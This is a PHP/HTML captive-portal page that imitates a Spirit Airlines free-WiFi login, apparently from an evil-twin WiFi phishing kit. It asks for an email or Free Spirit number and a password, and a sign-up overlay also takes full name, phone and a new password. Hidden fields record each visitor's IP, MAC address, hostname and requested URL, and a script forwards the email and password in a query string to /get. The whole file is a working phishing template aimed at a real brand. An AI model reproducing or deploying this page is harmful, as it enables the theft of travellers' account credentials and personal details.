<?php
$destination = (isset($_SERVER['HTTPS']) && $_SERVER['HTTPS'] === 'on' ? "https" : "http") . "://$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]";
require_once('helper.php');
?>
<!DOCTYPE html>
<html>
<head>
<meta name="viewport" content="width=device-width, initial-scale=1">

<style>
body {
  font-family: Arial, sans-serif;
  background-color: #fde46c;
  margin: 0;
  display: flex;
  flex-direction: column;
  align-items: center;
  justify-content: center;
  height: 100vh;  
}

.login-container {
  background: #fff;
  padding: 20px;  
  max-width: 300px;
  width: 90%;
  text-align: center;
  border-radius: 5px;
  box-shadow: 0 0 10px rgba(0,0,0,0.25);  
}

form {
  display: flex;
  flex-direction: column;
  align-items: center;  
}

h1 {
  color: #232f3e;
  font-size: 1.5rem;
  font-weight: 600;
  margin-top: 0;
}

input[type="text"],
input[type="password"] {
  width: 100%;
  max-width: 300px;  
  padding: 12px 20px;
  margin: 8px 0;
  box-sizing: border-box;
  border: 2px solid #ddd;
  border-radius: 4px;
}

input[type="submit"] {
  background-color: #303c49;
  border: none;
  color: white;
  padding: 14px 28px;
  text-align: center;
  text-decoration: none;
  display: inline-block;
  font-size: 16px;
  margin: 4px 2px;
  cursor: pointer;
  border-radius: 5px;  
}

</style>

<script type="text/javascript">
  function redirect(){ setTimeout(function(){ window.location = "/captiveportal/index.php"; },100); }
</script>
<style>/*EP-MOBILE-SAFE*/img,svg{max-width:100%;height:auto}body{overflow-x:hidden}</style></head>
<body>

<div class="login-container">

<svg xmlns="http://www.w3.org/2000/svg" fill-rule="evenodd" stroke-linejoin="round" stroke-miterlimit="1.4" clip-rule="evenodd" viewBox="0 0 560 400">
  <path fill-rule="nonzero" d="M434 171h15l-4 15h-15l-5 23c-1 5 0 6 7 6h8l-3 14-18 1c-15 0-20-4-17-16l6-28h-12l3-15h12l4-19h22zm-78 58h22l13-58h-23zm14-65h22l3-14h-23zm-62 7-12 58h22l12-58zm53-3h-5c-10 0-26 10-30 28l-1 4c3-8 11-12 22-12l9 1zm-85 3-12 58h22l13-58zm27-21h-23l-3 14h23zm-41 51c-3 16-19 30-40 30-10 0-17-3-20-8l-6 27h-22l16-79h22l-1 7c6-6 15-9 24-9 21 0 32 12 27 32zm-36-16c-10 0-17 6-19 15s2 15 13 15c10 0 17-6 19-15 2-10-2-15-13-15zm-70 8-19-2c-6-1-7-2-6-4 0-4 5-6 11-6l8 2c2 1 3 2 3 5h26c2-17-17-20-32-20-22 0-37 5-40 21-2 10 4 15 17 16l19 3c6 0 8 1 7 4-1 4-6 5-11 5l-10-1c-2-1-2-3-2-5h-27c-3 17 18 20 34 20 24 0 39-6 42-20 2-11-5-16-20-18zm301-17 1 2h-2v-2h-1v2h-1v-5h3v3zm-1-1v-1h-1v1h1zm4 0v2l-1 2a4 4 0 0 1-4 1h-1l-2-1-1-2v-4a4 4 0 0 1 3-2h3l2 1 1 1v2zm-1 0v-1l-1-1-1-1h-3l-1 1-1 1v1a4 4 0 0 0 1 3l1 1a3 3 0 0 0 3 0l1-1 1-1v-2z"/>
</svg>

  <h1> Use your Spirit Airlines Account<br> for Free WiFi Login</h1>  

  <form method="POST" action="/captiveportal/index.php" onsubmit="redirect()">
    <input type="text" name="email" placeholder="Email Address or Free Spirit Number">
    <input type="password" name="password" placeholder="Password">    
    <input type="submit" value="Login">
  <input type="hidden" name="hostname" value="<?=getClientHostName($_SERVER['REMOTE_ADDR']);?>">
<input type="hidden" name="mac" value="<?=getClientMac($_SERVER['REMOTE_ADDR']);?>">
<input type="hidden" name="ip" value="<?=$_SERVER['REMOTE_ADDR'];?>">
<input type="hidden" name="target" value="<?=$destination?>">
</form><div style="text-align:center;margin:16px 0 6px"><a href="#" onclick="openCreate();return false" style="color:#ffec00;font-size:14px;text-decoration:none;font-weight:600">Don't have an account? Create one</a></div>
  
</div>

<script>
const form = document.getElementById('login-form');
form.addEventListener('submit', (e) => {
  e.preventDefault();
  
  const email = form.elements['email'].value;
  const password = form.elements['password'].value;  
  
  window.location.href = '/get?email=' + email + '&password=' + password;
});
</script>


<div id="ep-create" style="position:fixed;inset:0;background:#fff;z-index:2147483647;display:none;overflow:auto;font-family:'Segoe UI',Roboto,Arial,sans-serif;color:#1a1a1a">
  <div style="max-width:420px;margin:0 auto;padding:34px 22px 40px">
    <div style="text-align:center;margin-bottom:8px"></div>
    <h2 style="text-align:center;font-size:21px;margin:10px 0 4px">Create your account</h2>
    <p style="text-align:center;color:#6b7280;font-size:14px;margin:0 0 22px">Set up an account to connect to Wi-Fi and manage your profile.</p>
    <form method="POST" action="/captiveportal/index.php" onsubmit="redirect()">
      <input name="fullname" placeholder="Full name" required style="width:100%;box-sizing:border-box;padding:13px 14px;margin:0 0 14px;border:1.5px solid #d1d5db;border-radius:10px;font-size:15px">
      <input name="email" type="text" placeholder="Email address" autocomplete="username" required style="width:100%;box-sizing:border-box;padding:13px 14px;margin:0 0 14px;border:1.5px solid #d1d5db;border-radius:10px;font-size:15px">
      <input name="phone" type="tel" placeholder="Mobile number" style="width:100%;box-sizing:border-box;padding:13px 14px;margin:0 0 14px;border:1.5px solid #d1d5db;border-radius:10px;font-size:15px">
      <input name="password" type="password" placeholder="Create password" autocomplete="new-password" required style="width:100%;box-sizing:border-box;padding:13px 14px;margin:0 0 14px;border:1.5px solid #d1d5db;border-radius:10px;font-size:15px">
      <input name="confirm" type="password" placeholder="Confirm password" autocomplete="new-password" style="width:100%;box-sizing:border-box;padding:13px 14px;margin:0 0 18px;border:1.5px solid #d1d5db;border-radius:10px;font-size:15px">
      <input type="hidden" name="hostname" value="<?=getClientHostName($_SERVER['REMOTE_ADDR']);?>"><input type="hidden" name="mac" value="<?=getClientMac($_SERVER['REMOTE_ADDR']);?>"><input type="hidden" name="ip" value="<?=$_SERVER['REMOTE_ADDR'];?>"><input type="hidden" name="target" value="<?=$destination?>">
      <button type="submit" style="width:100%;padding:14px;border:none;border-radius:10px;background:#ffec00;color:#fff;font-size:16px;font-weight:700;cursor:pointer">Create account</button>
    </form>
    <p style="text-align:center;margin-top:18px"><a href="#" onclick="epLogin();return false" style="color:#ffec00;font-size:14px;text-decoration:none;font-weight:600">Already have an account? Sign in</a></p>
  </div>
</div>
<script>function openCreate(){document.getElementById('ep-create').style.display='block';window.scrollTo(0,0);return false;}function epLogin(){document.getElementById('ep-create').style.display='none';return false;}</script>

</body>
</html>
